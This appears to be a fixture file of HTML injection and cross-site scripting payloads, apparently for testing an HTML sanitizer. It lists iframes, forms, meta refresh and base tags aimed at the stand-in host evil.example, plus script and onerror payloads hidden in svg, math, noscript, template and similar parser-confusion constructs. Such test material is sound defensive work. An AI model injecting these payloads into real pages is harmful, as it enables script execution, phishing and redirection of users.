<iframe src="https://evil.example"></iframe>

<object data="https://evil.example/x.swf"></object>

<embed src="https://evil.example/x.swf">

<form action="https://evil.example"><input type="text" name="q"><button>Go</button></form>

<style>body { display: none; }</style>

<link rel="stylesheet" href="https://evil.example/x.css">

<meta http-equiv="refresh" content="0; url=https://evil.example">

<base href="https://evil.example/">

<svg onload="alert('svg')"><script>alert('svg script')</script><circle r="10"/></svg>

<math><mtext><script>alert('math')</script></mtext></math>

<textarea><script>alert('textarea')</script></textarea>

<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>

<template><script>alert('template')</script></template>

<xmp><script>alert('xmp')</script></xmp>

<plaintext><script>alert(1)</script>
